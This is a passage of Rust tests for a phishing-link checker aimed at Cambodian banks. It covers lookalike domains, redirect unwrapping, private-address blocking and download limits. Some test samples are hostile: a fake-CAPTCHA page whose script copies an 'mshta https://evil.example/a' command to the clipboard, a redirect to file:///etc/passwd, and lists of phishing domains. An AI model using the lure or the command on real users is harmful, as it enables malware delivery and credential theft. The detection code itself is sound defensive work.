        assert!(!hides("Click here", "https://evil.example/x"));
        assert!(!hides("setup.zip", "https://github.com/a/b"));
        assert!(!hides("facebook.com", "https://fb.com/page"));
    }

    #[test]
    fn pages_that_tell_you_to_paste_a_command_are_flagged() {
        let page = "<h1>Verify you are human</h1><li>Press <b>Win</b> + <b>R</b></li>
            <li>Press <b>Ctrl</b> + <b>V</b></li><li>Press Enter</li>";
        assert_eq!(html_signals(page), [Signal::PasteCommand]);
        assert!(html_signals("<p>Press Ctrl + V to paste your text</p>").is_empty());
    }

    #[test]
    fn tutorials_about_commands_are_not_flagged() {
        let filler = "<p>More about the registry.</p>".repeat(20);
        for page in [
            format!("<p>Press Windows + R, type regedit.</p>{filler}<p>Paste the key here.</p>"),
            "<pre>powershell -c \"irm get.scoop.sh | iex\"</pre>".to_owned(),
            "<p>Press Win+R, then paste the path with Ctrl+V.</p>".to_owned(),
        ] {
            assert!(html_signals(&page).is_empty(), "{page}");
        }
        let hidden = r#"<p>I'm not a robot</p><script>navigator.clipboard.writeText("mshta https://evil.example/a")</script>"#;
        assert_eq!(html_signals(hidden), [Signal::PasteCommand]);
    }

    #[tokio::test]
    async fn redirect_links_of_big_sites_are_judged_by_where_they_go() {
        let checker = LinkChecker::offline().unwrap();
        for url in [
            "https://www.google.com/url?q=https://ababank-verify.top/login&sa=D",
            "https://l.facebook.com/l.php?u=https%3A%2F%2Fababank-verify.top%2F",
            "https://www.youtube.com/redirect?q=https%3A%2F%2Fababank-verify.top",
            "https://www.google.com/amp/s/ababank-verify.top/login",
        ] {
            let check = checker
                .check_without_visiting(Url::parse(url).unwrap())
                .await;
            assert_eq!(check.signals, [Signal::Lookalike("ABA")], "{url}");
            let Subject::Link(link) = check.subject else {
                panic!()
            };
            assert_eq!(link.redirected_to.as_deref(), Some("ababank-verify.top"));
        }
        for url in [
            "https://www.google.com/search?q=https://ababank-verify.top",
            "https://www.google.com/url?q=https://www.ababank.com/en",
        ] {
            let check = checker
                .check_without_visiting(Url::parse(url).unwrap())
                .await;
            assert!(check.signals.is_empty(), "{url}");
        }
    }

    #[test]
    fn programs_are_found_in_queries_and_before_a_last_slash() {
        let kind = |url: &str| program_in_path(&Url::parse(url).unwrap());
        for url in [
            "https://evil.example/dl/ABA.apk/",
            "https://evil.example/get?file=ABA.apk",
            "https://evil.example/get?id=1&filename=ABA%20Mobile.apk",
        ] {
            assert_eq!(kind(url), Some(FileKind::AndroidApp), "{url}");
        }
        assert_eq!(kind("https://example.com/search?q=setup.exe"), None);
    }

    #[tokio::test]
    async fn sites_that_refuse_head_still_show_their_redirect() {
        let server = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = Url::parse(&format!("http://{}/", server.local_addr().unwrap())).unwrap();
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = server.accept().await {
                let mut request = [0; 1024];
                let read = socket.read(&mut request).await.unwrap_or(0);
                let answer = match request[..read].starts_with(b"HEAD") {
                    true => "HTTP/1.1 405 No\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                    false => {
                        "HTTP/1.1 302 Found\r\nLocation: https://evil.example/\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    }
                };
                let _ = socket.write_all(answer.as_bytes()).await;
            }
        });
        let http = Client::builder()
            .redirect(redirect::Policy::none())
            .no_proxy()
            .build()
            .unwrap();
        let next = next_hop(&http, &url).await;
        assert_eq!(next.unwrap().as_str(), "https://evil.example/");
    }

    #[test]
    fn downloads_are_named_by_their_headers() {
        let kind = |mime: &str, disposition: &str| downloaded(mime, disposition);
        let octets = "application/octet-stream";
        assert_eq!(
            kind(octets, "attachment; filename=\"ABA Mobile.apk\""),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(
            kind(octets, "attachment; filename*=UTF-8''salary.exe"),
            Some(FileKind::WindowsProgram)
        );
        assert_eq!(
            kind("application/vnd.android.package-archive", ""),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(kind("application/pdf", "inline; filename=a.pdf"), None);
        assert_eq!(kind("text/html", ""), None);
    }

    #[test]
    fn private_and_special_addresses_are_blocked() {
        for ip in [
            "10.0.0.1",
            "127.0.0.1",
            "169.254.169.254",
            "172.16.0.1",
            "192.168.1.1",
            "100.64.0.1",
            "0.0.0.0",
            "255.255.255.255",
            "::1",
            "::",
            "fe80::1",
            "fc00::1",
            "::ffff:127.0.0.1",
            "64:ff9b::a00:1",
            "::ffff:0:7f00:1",
            "::ffff:0:192.168.1.1",
            "64:ff9b:1::7f00:1",
            "64:ff9b:1:a00:0:100::",
            "64:ff9b:1:a00:1:808:808:808",
            "64:ff9b:1:ffff:ffff:ffff:808:808",
            "2002:7f00:1::1",
            "2002:808:808::1",
            "2001::1",
            "2001:0:808:808::1",
            "fec0::1",
            "feff::1",
            "192.0.0.1",
            "192.0.0.171",
            "::ffff:192.0.0.8",
        ] {
            assert!(!is_public(ip.parse().unwrap()), "{ip}");
        }
        for ip in [
            "8.8.8.8",
            "1.1.1.1",
            "192.0.1.1",
            "64:ff9b::808:808",
            "::ffff:0:808:808",
            "2606:4700:4700::1111",
            "2001:4860:4860::8888",
        ] {
            assert!(is_public(ip.parse().unwrap()), "{ip}");
        }
    }

    #[test]
    fn official_and_unrelated_domains_are_not_lookalikes() {
        for host in [
            "ababank.com",
            "www.ababank.com",
            "link.payway.com.kh",
            "www.acledabank.com.kh",
            "www.wingbank.com.kh",
            "bakong.nbc.gov.kh",
            "www.mef.gov.kh",
            "google.com",
            "t.me",
            "facebook.com",
            "khmertimeskh.com",
            "abacus.com",
            "alabama.gov",
            "wingstop.com",
            "bangkokbank.com",
            "canadiabank.com.kh",
            "bankofamerica.com",
            "asiabank.com",
            "advancebooks.com",
            "princebank.com.kh",
            "sathapana.com.kh",
            "ppcbank.com.kh",
            "chipmongbank.com",
            "sabay.com.kh",
            "freshnewsasia.com",
            "smart.com.kh",
            "bakingclub.com",
            "acledainternetbank.com.kh",
            "acledabankmb.com.kh",
            "acledasecurities.com.kh",
            "acledabank.com.la",
            "bakong.acledabank.com.kh",
            "bakong.maybank2u.com.kh",
            "bakong.icbc.com.kh",
            "bakong.cimbcambodia.com",
            "web.telegram.org",
            "t.me",
            "arrival.gov.kh",
            "hatthabank.com",
            "kbprasacbank.com.kh",
            "academy.com",
            "accenture.com",
            "acer.com",
            "canadiantire.com",
            "chipmong.com",
            "telegraph.co.uk",
            "www.cellcard.com.kh",
            "metfone.com.kh",
            "www.truemoney.com.kh",
            "truemoney.com",
            "smartphone.com",
        ] {
            assert!(lookalike_signals(host).is_empty(), "{host}");
        }
    }

    #[test]
    fn gov_outside_a_governments_address_is_a_lookalike() {
        let missed: Vec<_> = [
            "parking-gov.example",
            "gov-parking.example",
            "id.parking-gov.example",
            "gov.parking.example",
            "parking.gov.example",
            "gov.example",
            "www.my-gov-id.example",
            "parking-gov.top",
            "parking-gov.com",
            "parking-gov.com.kh",
            "gov.com.kh",
            "parking-gov.vercel.app",
            "parking.gov.cc",
            "parking.gov.tk",
            "www.gov.kh.parking.example",
            "gov.uk.parking.example",
            "gov.wales.parking.example",
            "parking-gov.wales",
            "e-gov.cc",
            "e-gov.com.kh",
            "my.e-gov.example",
            "e-gov.parking.kz",
            "harvard-gov.example",
            "gov.parking.ac",
            "parking.gov-kh.example",
            "kh-gov.example",
            "go-kh.example",
            "parking.go-kh.example",
            "parking-go-kh.example",
        ]
        .into_iter()
        .filter(|host| lookalike_signals(host) != [Signal::Lookalike(GOVERNMENT)])
        .collect();
        assert!(missed.is_empty(), "{missed:#?}");
        let flagged: Vec<_> = [
            "gov.uk",
            "www.gov.uk",
            "www.tax.service.gov.uk",
            "rd.go.th",
            "www.pajak.go.id",
            "www.e-gov.go.jp",
            "my-gov.gov.au",
            "alabama.gov",
            "www.usa.gov",
            "kh.usembassy.gov",
            "travel.gov.vn",
            "www.gov.sg",
            "go.gov.sg",
            "gov.si",
            "www.gov.ro",
            "www2.gov.bc.ca",
            "www.gov.scot",
            "www.gov.wales",
            "egov.kz",
            "www.e-gov.az",
            "gov.harvard.edu",
            "www.gov.cam.ac.uk",
            "tax.gov.kh",
            "govtech.com",
            "opengov.com",
            "governor.example",
            "gove.example",
            "lets-go.example",
            "go-khmer.example",
            "go.kh.example",
            "tango-kh.example",
        ]
        .into_iter()
        .filter(|host| !lookalike_signals(host).is_empty())
        .collect();
        assert!(flagged.is_empty(), "{flagged:#?}");
    }

    #[test]
    fn phishing_domains_published_by_banks_are_lookalikes() {
        let cases = [
            ("ababkonline.com", "ABA"),
            ("ababnkonline.com", "ABA"),
            ("babbank.com", "ABA"),
            ("ababakn.com", "ABA"),
            ("ababnk.com", "ABA"),
            ("abacamb.com", "ABA"),
            ("ababcambodia.org", "ABA"),
            ("ababankonline.com", "ABA"),
            ("advancebankasia.com", "ABA"),
            ("advancedbankasia.com", "ABA"),
            ("ababankofasla.xyz", "ABA"),
            ("aba-verify.com", "ABA"),
            ("ababank.com.secure-login.top", "ABA"),
            ("acledab.com.cam", "ACLEDA"),
            ("acledabnk.com", "ACLEDA"),
            ("wingbank-online.com", "Wing"),
            ("wingapp.xyz", "Wing"),
            ("bakong-khqr.site", "Bakong"),
            ("gov-kh.site", GOVERNMENT),
            ("ababkonline.web.app", "ABA"),
            ("theababank.com", "ABA"),
            ("myababank.com", "ABA"),
            ("acle-da.com", "ACLEDA"),
            ("kh.bank.aceldaa.com", "ACLEDA"),
            ("acledainternetbank.com", "ACLEDA"),
            ("wingbank-lucky-gift.com", "Wing"),
            ("vattanaccommercialbank.com", "Vattanac"),
            ("chipmongcommercialbank.com", "Chip Mong"),
            ("hatthabanks.com", "Hattha"),
            ("sathapanabank.com", "Sathapana"),
            ("telegrams.org-web.net", "Telegram"),
            ("cambodia-e-arrival.com", GOVERNMENT),
            ("cambodiaimmigration.org", GOVERNMENT),
            ("cellcard-gift.com", "Cellcard"),
            ("metfone-topup.xyz", "Metfone"),
            ("smartaxiata-reward.com", "Smart"),
            ("truemoneykh.online", "TrueMoney"),
        ];
        for (host, brand) in cases {
            assert_eq!(
                lookalike_signals(host),
                [Signal::Lookalike(brand)],
                "{host}"
            );
        }
    }

    #[test]
    fn reads_title_site_name_and_password_fields() {
        let page = parse_page(
            r#"<html><head><title>
              ABA Bank &amp; Login </title><meta content="ABA" property="og:site_name">
              <meta property="og:title" content="Designer Gang"></head>
              <form><input name=p type="password"></form>"#,
        );
        assert_eq!(page.title.as_deref(), Some("ABA Bank & Login"));
        assert_eq!(page.site_name.as_deref(), Some("ABA"));
        assert_eq!(page.og_title.as_deref(), Some("Designer Gang"));
        assert!(page.asks_password);
        assert_eq!(parse_page("<p>hello</p>"), Page::default());
    }

    #[test]
    fn pages_naming_a_bank_are_brand_claims() {
        assert_eq!(claimed_brand("ABA Bank - Online Login"), Some("ABA"));
        assert_eq!(claimed_brand("ACLEDA ToanChet"), Some("ACLEDA"));
        assert_eq!(
            claimed_brand("Wing Bank | Verify your account"),
            Some("Wing")
        );
        assert_eq!(claimed_brand("Wingstop Chicken Wings"), None);
        assert_eq!(claimed_brand("Wing Stop"), None);
        assert_eq!(claimed_brand("My travel blog"), None);
        let page = Page {
            title: Some("ABA Bank Login".to_owned()),
            asks_password: true,
            ..Page::default()
        };
        assert_eq!(
            page_signals(&page, &[]),
            [Signal::BrandClaim("ABA"), Signal::PasswordPage]
        );
        assert_eq!(
            page_signals(&page, &[Signal::Lookalike("ABA")]),
            [Signal::PasswordPage]
        );
    }

    #[test]
    fn support_style_usernames_with_a_bank_name_are_impersonation() {
        for (name, brand) in [
            ("ABA_Support_KH", "ABA"),
            ("acleda_help", "ACLEDA"),
            ("WingBankService", "Wing"),
            ("telegram_support", "Telegram"),
        ] {
            assert_eq!(impersonated_brand(name), Some(brand), "{name}");
        }
        for name in [
            "ABABankOfficial",
            "telegram",
            "CheckSen_bot",
            "sokdara_help",
            "abacus_team",
        ] {
            assert_eq!(impersonated_brand(name), None, "{name}");
        }
    }

    #[test]
    fn names_that_copy_checksen_are_impersonation() {
        for name in [
            "CheckSen_help_bot",
            "checksen",
            "Check_Sen_bot",
            "CheckSenbot",
            "CheckSen_b0t",
            "Ch3ck53n_bot",
            "my_checksen",
            "cheksen",
            "Cheksen_bot",
            "CheckSenAlerts_kh",
        ] {
            assert!(copies_checksen(name, None), "{name}");
            for link in [
                format!("https://t.me/{name}?start=quiz"),
                format!("https://telegram.me/{name}"),
            ] {
                let signals = url_signals(&Url::parse(&link).unwrap());
                assert_eq!(signals, [Signal::ImpersonatedAccount("CheckSen")], "{link}");
            }
        }
        for name in [
            "CheckSen_bot",
            "checksen_BOT",
            "CheckSenAlerts",
            "checksum_bot",
            "sencheck",
            "sokdara",
        ] {
            assert!(!copies_checksen(name, None), "{name}");
            let link = Url::parse(&format!("https://t.me/{name}")).unwrap();
            assert!(url_signals(&link).is_empty(), "{name}");
        }
        let other = Url::parse("https://example.com/CheckSen_help_bot").unwrap();
        assert!(url_signals(&other).is_empty());
        // The name Telegram gives this bot, when it isn't the usual one.
        assert!(copies_checksen("CheckSen_test_bot", None));
        assert!(!copies_checksen(
            "CheckSen_test_bot",
            Some("checksen_Test_bot")
        ));
        assert!(!copies_checksen("CheckSen_bot", Some("CheckSen_test_bot")));
    }

    #[test]
    fn the_name_telegram_gives_the_bot_is_its_own() {
        let name = "CheckSen_staging_bot";
        assert!(is_copycat(name) && !is_own_account(name));
        set_own_bot(name);
        assert!(!is_copycat(name) && is_own_account("checksen_STAGING_bot"));
        assert_eq!(copied_brand(name), None);
        let link = Url::parse(&format!("https://t.me/{name}")).unwrap();
        assert!(url_signals(&link).is_empty());
        // The usual names stay its own, and other copies stay copies.
        assert!(!is_copycat("CheckSen_bot") && !is_copycat("CheckSenAlerts"));
        assert!(is_copycat("CheckSen_help_bot"));
    }

    #[test]
    fn unknown_domain_age_is_never_new() {
        assert!(!is_new_domain(None));
        assert!(is_new_domain(Some(3)));
        assert!(!is_new_domain(Some(400)));
    }

    #[test]
    fn plural_squats_of_long_brand_names_are_lookalikes() {
        assert_eq!(
            lookalike_signals("canadias.com"),
            [Signal::Lookalike("Canadia")]
        );
        assert!(lookalike_signals("wings.com").is_empty());
        assert!(lookalike_signals("canada.ca").is_empty());
        assert!(lookalike_signals("canadiabank.com.kh").is_empty());
    }

    #[test]
    fn punycode_is_flagged() {
        assert!(lookalike_signals("xn--bkong-5ua.com").contains(&Signal::Punycode));
    }

    #[test]
    fn only_explicit_http_urls_are_parsed() {
        assert!(parse_http_url("https://bit.ly/abc").is_some());
        assert!(parse_http_url("HTTP://example.com").is_some());
        assert!(parse_http_url("ftp://example.com").is_none());
        assert!(parse_http_url("example.com").is_none());
        assert!(parse_http_url("00020101021229180014jonhsmith@nbcq5204").is_none());
    }

    #[tokio::test]
    async fn an_install_ask_joins_only_a_link_that_looks_bad() {
        use crate::analyzers::{Check, join_install, text};
        let joins = async |url: &str, signal: Signal, end: Option<&str>| {
            let url = Url::parse(url).unwrap();
            let mut link = LinkChecker::offline().unwrap().check(url).await;
            link.signals = vec![signal];
            if let Subject::Link(link) = &mut link.subject {
                link.redirected_to = end.map(str::to_owned);
            }
            let mut ask = text::check("EDC: install our new app from this link");
            let mut brought = [
                Check {
                    subject: Subject::Text,
                    signals: vec![Signal::MoveMoneyOut],
                },
                link,
            ];
            join_install(&mut ask, &mut brought);
            assert_eq!(brought[0].signals, [Signal::MoveMoneyOut]);
            let joined = brought[1].signals.contains(&Signal::InstallFromLink);
            assert_eq!(ask.signals.is_empty(), joined);
            joined
        };
        let (site, service) = ("https://power.example", "https://bank.onelink.me/a1");
        assert!(joins(site, Signal::Punycode, None).await);
        assert!(!joins(site, Signal::PasswordPage, None).await);
        assert!(joins(service, Signal::NewDomain, None).await);
        assert!(!joins(service, Signal::Lookalike("ABA"), None).await);
        assert!(joins(service, Signal::Lookalike("ABA"), Some("aba-app.top")).await);
    }

    #[tokio::test]
    async fn loopback_links_are_never_fetched() {
        let checker = LinkChecker::new().unwrap();
        let url = parse_http_url("http://127.0.0.1:9/").unwrap();
        let outside = checker.outside.as_ref().unwrap();
        let chain = outside
            .follow_redirects(url.clone(), Instant::now() + REDIRECT_BUDGET)
            .await;
        assert_eq!(chain, [url]);
    }

    /// Finds no names but counts them, since looking one up already tells someone.
    struct Counts(Arc<AtomicUsize>);

    impl Resolve for Counts {
        fn resolve(&self, _: Name) -> Resolving {
            self.0.fetch_add(1, Ordering::Relaxed);
            Box::pin(async { Err("not in tests".into()) })
        }
    }

    #[tokio::test]
    async fn offline_checks_use_only_the_link_itself() {
        let asked = Arc::new(AtomicUsize::new(0));
        let client = || {
            Client::builder()
                .no_proxy()
                .dns_resolver(Arc::new(Counts(asked.clone())))
                .build()
                .unwrap()
        };
        let with_lookups = |checker: LinkChecker| {
            checker
                .with_safe_browsing(Some(SafeBrowsing::with_client_for_tests(client())))
                .with_abusech(Some(Arc::new(AbuseCh::with_client_for_tests(client()))))
        };
        let offline = with_lookups(LinkChecker::offline().unwrap());
        // An address needs no name looked up, so this is what stops links like the third one.
        assert!(offline.outside.is_none());
        let fake = "https://ababank-verify.top/login?token=s3cret";
        for (url, signals, end) in [
            (fake, vec![Signal::Lookalike("ABA")], None),
            (
                "https://l.facebook.com/l.php?u=https%3A%2F%2Fababank-verify.top%2F",
                vec![Signal::Lookalike("ABA")],
                Some("ababank-verify.top"),
            ),
            ("http://45.12.3.4/login", vec![Signal::BareAddress], None),
            (
                "https://evil.example/dl/ABA.apk",
                vec![Signal::DownloadsProgram(FileKind::AndroidApp)],
                None,
            ),
            ("https://www.ababank.com/en", vec![], None),
        ] {
            let url = Url::parse(url).unwrap();
            let visited = offline.open(url.clone(), Visit::Read).await;
            assert!(visited.text.is_none());
            let read = visited.check;
            for (check, in_file) in [
                (read, false),
                (offline.check(url.clone()).await, false),
                (offline.check_without_visiting(url.clone()).await, true),
            ] {
                assert_eq!(check.signals, signals, "{url}");
                let Subject::Link(link) = check.subject else {
                    panic!("expected a link");
                };
                assert_eq!(link.redirected_to.as_deref(), end, "{url}");
                assert_eq!((link.age_days, link.title), (None, None), "{url}");
                assert_eq!(link.in_file, in_file, "{url}");
                assert_eq!(
                    link.site.is_some(),
                    url.host_str() == Some("www.ababank.com")
                );
            }
        }
        assert_eq!(asked.load(Ordering::Relaxed), 0);

        // The redirect, the page, its age, Safe Browsing and URLhaus.
        let online = LinkChecker::with_resolver_for_tests(Counts(asked.clone())).unwrap();
        with_lookups(online).check(Url::parse(fake).unwrap()).await;
        assert_eq!(asked.load(Ordering::Relaxed), 5);
    }

    /// Finds every name on this computer.
    struct Here;

    impl Resolve for Here {
        fn resolve(&self, _: Name) -> Resolving {
            let here = SocketAddr::from(([127, 0, 0, 1], 0));
            Box::pin(async move { Ok(Box::new(std::iter::once(here)) as Addrs) })
        }
    }

    /// Answers each path with these bytes, and keeps the requests.
    async fn site(answer: fn(&str, u16) -> Vec<u8>) -> (u16, Arc<Mutex<Vec<String>>>) {
        site_with(answer, async |mut socket, answer| {
            let _ = socket.write_all(&answer).await;
        })
        .await
    }

    async fn site_with<F>(
        answer: fn(&str, u16) -> Vec<u8>,
        send: impl Fn(TcpStream, Vec<u8>) -> F + Clone + Send + 'static,
    ) -> (u16, Arc<Mutex<Vec<String>>>)
    where
        F: Future<Output = ()> + Send,
    {
        let server = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = server.local_addr().unwrap().port();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let seen = requests.clone();
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = server.accept().await {
                let (seen, send) = (seen.clone(), send.clone());
                tokio::spawn(async move {
                    let mut request = [0; 4096];
                    let read = socket.read(&mut request).await.unwrap_or(0);
                    let request = String::from_utf8_lossy(&request[..read]).into_owned();
                    let path = request.split(' ').nth(1).unwrap_or_default();
                    let answer = answer(path, port);
                    seen.lock().unwrap().push(request);
                    send(socket, answer).await;
                });
            }
        });
        (port, requests)
    }

    fn http(status: &str, headers: &str, body: &[u8]) -> Vec<u8> {
        let head = format!("HTTP/1.1 {status}\r\n{headers}Connection: close\r\n\r\n");
        [head.as_bytes(), body].concat()
    }

    fn to(location: &str) -> Vec<u8> {
        http("302 Found", &format!("Location: {location}\r\n"), b"")
    }

    const APK: &str = "Content-Type: application/vnd.android.package-archive\r\n";
    const HTML: &str = "Content-Type: text/html\r\n";
    const MOST: usize = 64 * 1024;
    const BUDGET: Duration = Duration::from_millis(1500);

    fn here() -> LinkChecker {
        LinkChecker::with_resolver_for_tests(Here).unwrap()
    }

    fn at(address: &str) -> Program {
        Program {
            url: Url::parse(address).unwrap(),
            offered: false,
            kind: None,
        }
    }

    /// The name and the content of what this address downloads, and the bytes that arrived.
    async fn fetch(address: &str) -> (Option<(String, Result<Vec<u8>, Unread>)>, u64) {
        let received = AtomicU64::new(0);
        let file = here().download(at(address), MOST, BUDGET, &received).await;
        let file = file.map(|file| (file.name, file.bytes));
        (file, received.into_inner())
    }

    #[tokio::test]
    async fn real_banks_and_sign_ins_get_no_request() {
        let (port, requests) = site(|_, _| to("https://www.facebook.com/some.page")).await;
        for host in [
            "www.ababank.com",
            "www.pipay.com",
            "mail.google.com",
            "accounts.google.com",
            "login.microsoftonline.com",
        ] {
            let url = Url::parse(&format!("http://{host}:{port}/")).unwrap();
            let Subject::Link(link) = here().check(url).await.subject else {
                panic!("not a link");
            };
            assert_eq!(link.redirected_to, None, "{host}");
            assert_eq!(link.site, sites::identify(host));
        }
        assert!(requests.lock().unwrap().is_empty());

        let shop = Url::parse(&format!("http://shop.example:{port}/")).unwrap();
        here().check(shop).await;
        assert!(!requests.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn a_page_or_a_redirect_that_leads_on_is_judged_by_where_it_goes() {
        let (port, _) = site(|path, _| match path {
            "/wrapped" => to("https://l.facebook.com/l.php?u=https%3A%2F%2Faba-verify.top%2F"),
            _ => {
                let to = "<meta http-equiv=refresh content='0;url=https://aba-verify.top/'>";
                http("200 OK", HTML, format!("{to}<p>One moment</p>").as_bytes())
            }
        })
        .await;
        for path in ["page", "wrapped"] {
            let url = Url::parse(&format!("http://shop.example:{port}/{path}")).unwrap();
            let check = here().check(url).await;
            assert!(check.signals.contains(&Signal::Lookalike("ABA")), "{path}");
            let Subject::Link(link) = check.subject else {
                panic!("not a link");
            };
            assert!(link.unread, "{path}");
        }
    }

    #[tokio::test]
    async fn a_program_is_had_whatever_its_server_calls_it() {
        let (port, requests) = site(|path, port| match path {
            "/direct" => http("200 OK", APK, b"MZ app"),
            "/one" => to("/two"),
            "/two" => to(&format!("http://other.example:{port}/ABA%20Mobile.apk")),
            "/ABA%20Mobile.apk" => http("200 OK", "Content-Type: text/plain\r\n", b"MZ app"),
            "/page.apk" => http("200 OK", HTML, b"MZ app"),
            "/get?id=4" => http(
                "200 OK",
                "Set-Cookie: a=b\r\nContent-Disposition: attachment; filename=\"../x/E-Tax.apk\"\r\n",
                b"MZ app",
            ),
            "/chunked.apk" => http(
                "200 OK",
                "Transfer-Encoding: chunked\r\n",
                b"3\r\nMZ \r\n3\r\napp\r\n0\r\n\r\n",
            ),
            _ => http("404 Not Found", APK, b"MZ app"),
        })
        .await;
        for (path, name) in [
            ("direct", "direct"),
            ("one", "ABA Mobile.apk"),
            ("page.apk", "page.apk"),
            ("get?id=4", "E-Tax.apk"),
            ("chunked.apk", "chunked.apk"),
        ] {
            let (file, received) = fetch(&format!("http://app.example:{port}/{path}")).await;
            let (named, bytes) = file.expect(path);
            assert_eq!(
                (named.as_str(), bytes.unwrap().as_slice()),
                (name, &b"MZ app"[..])
            );
            assert_eq!(received, 6, "{path}");
        }
        let gone = fetch(&format!("http://app.example:{port}/gone.apk")).await;
        assert!(gone.0.is_none());
        for request in requests.lock().unwrap().iter() {
            let request = request.to_ascii_lowercase();
            for secret in ["cookie", "authorization", "referer"] {
                assert!(!request.contains(secret), "{request}");
            }
        }
    }

    #[tokio::test]
    async fn a_download_never_goes_where_a_link_may_not() {
        let (port, requests) = site(|path, port| match path {
            "/loop" => to("/loop"),
            "/v4" => to(&format!("http://127.0.0.1:{port}/in.apk")),
            "/v6" => to(&format!("http://[::1]:{port}/in.apk")),
            "/mapped" => to(&format!("http://[::ffff:127.0.0.1]:{port}/in.apk")),
            "/number" => to(&format!("http://2130706433:{port}/in.apk")),
            "/local6" => to(&format!("http://[fd00::1]:{port}/in.apk")),
            "/user" => to(&format!("http://me:secret@app.example:{port}/in.apk")),
            "/store" => to(&format!("http://play.google.com:{port}/in.apk")),
            "/file" => to("file:///etc/passwd"),
            "/nowhere" => http("302 Found", "", b""),
            _ => http("200 OK", APK, b"MZ app"),
        })
        .await;
        for path in [
            "loop", "v4", "v6", "mapped", "number", "local6", "user", "store", "file", "nowhere",
        ] {
            let (file, received) = fetch(&format!("http://app.example:{port}/{path}")).await;
            assert!(file.is_none() && received == 0, "{path}");
        }
        for address in ["127.0.0.1", "[::1]", "me@app.example"] {
            let (file, _) = fetch(&format!("http://{address}:{port}/in.apk")).await;
            assert!(file.is_none(), "{address}");
        }
        let requests = requests.lock().unwrap().clone();
        assert!(!requests.iter().any(|request| request.contains("in.apk")));
        let looped = |request: &&String| request.contains("/loop");
        assert_eq!(requests.iter().filter(looped).count(), MAX_REDIRECTS + 1);
    }

    #[tokio::test]
    async fn a_redirect_from_https_to_http_is_checked_like_any_other() {
        let from = Url::parse("https://app.example/get").unwrap();
        let hop = |location: &str| from.join(location).unwrap();
        assert!(is_followable(&hop("http://other.example/app.apk")));
        assert!(!is_followable(&hop("http://192.168.1.1/app.apk")));
        assert!(!is_followable(&hop("http://me@other.example/app.apk")));
    }

    #[tokio::test]
    async fn a_file_over_the_limit_is_dropped_as_it_arrives() {
        let (port, _) = site(|path, _| {
            let big = vec![b'M'; MOST + 1];
            match path {
                "/big.apk" => http("200 OK", APK, &big),
                "/fits.apk" => http("200 OK", APK, &big[1..]),
                // Says it is small, and only that much is read.
                "/short.apk" => http("200 OK", "Content-Length: 6\r\n", &big),
                // Says it is bigger than it is.
                "/long.apk" => http("200 OK", "Content-Length: 99999\r\n", b"MZ app"),
                _ => http("200 OK", "Content-Encoding: gzip\r\n", b"\x1f\x8b\x08"),
            }
        })
        .await;
        let get = async |path: &str| fetch(&format!("http://app.example:{port}/{path}")).await;
        let (file, received) = get("big.apk").await;
        assert_eq!(file.unwrap().1, Err(Unread::TooBig(0)));
        assert!(received > MOST as u64);
        assert_eq!(get("fits.apk").await.0.unwrap().1.unwrap().len(), MOST);
        assert_eq!(get("short.apk").await.0.unwrap().1.unwrap().len(), 6);
        let (file, _) = get("long.apk").await;
        assert_eq!(file.unwrap().1, Err(Unread::DownloadFailed));
        let (file, received) = get("packed.apk").await;
        assert_eq!(
            (file.unwrap().1, received),
            (Err(Unread::DownloadFailed), 0)
        );
    }

    #[tokio::test]
    async fn a_file_without_an_end_stops_at_the_limit() {
        let (port, _) = site_with(
            |_, _| http("200 OK", APK, b"MZ"),
            async |mut socket, head| {
                let _ = socket.write_all(&head).await;
                while socket.write_all(&[7; 8192]).await.is_ok() {}
            },
        )
        .await;
        let (file, received) = fetch(&format!("http://app.example:{port}/a.apk")).await;
        assert_eq!(file.unwrap().1, Err(Unread::TooBig(0)));
        assert!(received < 20 * MOST as u64, "{received}");
    }

    #[tokio::test]
    async fn a_slow_download_ends_at_the_deadline_however_it_is_slow() {
        for (name, every) in [("silent", 0), ("stall", 60_000), ("drip", 20)] {
            let (port, _) = site_with(
                |_, _| http("200 OK", APK, b"MZ"),
                move |mut socket: TcpStream, head: Vec<u8>| async move {
                    if every > 0 {
                        let _ = socket.write_all(&head).await;
                    }
                    loop {
                        tokio::time::sleep(Duration::from_millis(every.max(1))).await;
                        if every > 0 && socket.write_all(b"7").await.is_err() {
                            break;
                        }
                    }
                },
            )
            .await;
            let started = Instant::now();
            let (file, _) = fetch(&format!("http://app.example:{port}/a.apk")).await;
            let took = started.elapsed();
            assert_eq!(file.unwrap().1, Err(Unread::DownloadFailed), "{name}");
            assert!((BUDGET..BUDGET * 3).contains(&took), "{name}: {took:?}");
        }
    }

    #[tokio::test]
    async fn a_web_page_is_not_a_program_whatever_its_address_says() {
        let (port, _) = site(|path, _| match path {
            "/page.apk" => http("200 OK", APK, b"<!DOCTYPE html><h1>Get our app</h1>"),
            "/words.apk" => http("200 OK", HTML, b"Not found"),
            "/empty.apk" => http("200 OK", APK, b""),
            "/long.apk" => {
                let body = [&b"<html>"[..], &vec![b' '; 4 * MOST]].concat();
                http("200 OK", APK, &body)
            }
            _ => http("200 OK", "Content-Type: image/png\r\n", b"\x89PNG"),
        })
        .await;
        for path in ["page.apk", "words.apk", "empty.apk", "long.apk", "logo"] {
            let (file, _) = fetch(&format!("http://app.example:{port}/{path}")).await;
            assert!(file.is_none(), "{path}");
        }
    }

    /// Checks the risk each page gets on an address that says nothing, without AI.
    fn levels(pages: &[(&str, Level)]) {
        for (html, expected) in pages {
            let html = format!("<html><head></head>{html}</html>").into_bytes();
            let (page, _) = read_page(html, true, Visit::Quiet, None, &|_| {}).unwrap();
            let check = Check {
                subject: if page.unread {
                    Subject::Unreadable
                } else {
                    Subject::Text
                },
                signals: page_signals(&page, &[]),
            };
            let level = verdict::decide(&check);
            assert_eq!(level, *expected, "{page:?}: {:?}", check.signals);
        }
    }

    #[test]
    fn fake_bank_pages_are_caught_without_ai() {
        levels(&[
            (
                "<title>ABA Bank Login</title><input name=user><input type=password>",
                Level::Suspicious,
            ),
            (
                "<title>ABA Mobile Banking</title><input type=tel placeholder='Phone number'><input type=tel name=pin>",
                Level::HighRisk,
            ),
            (
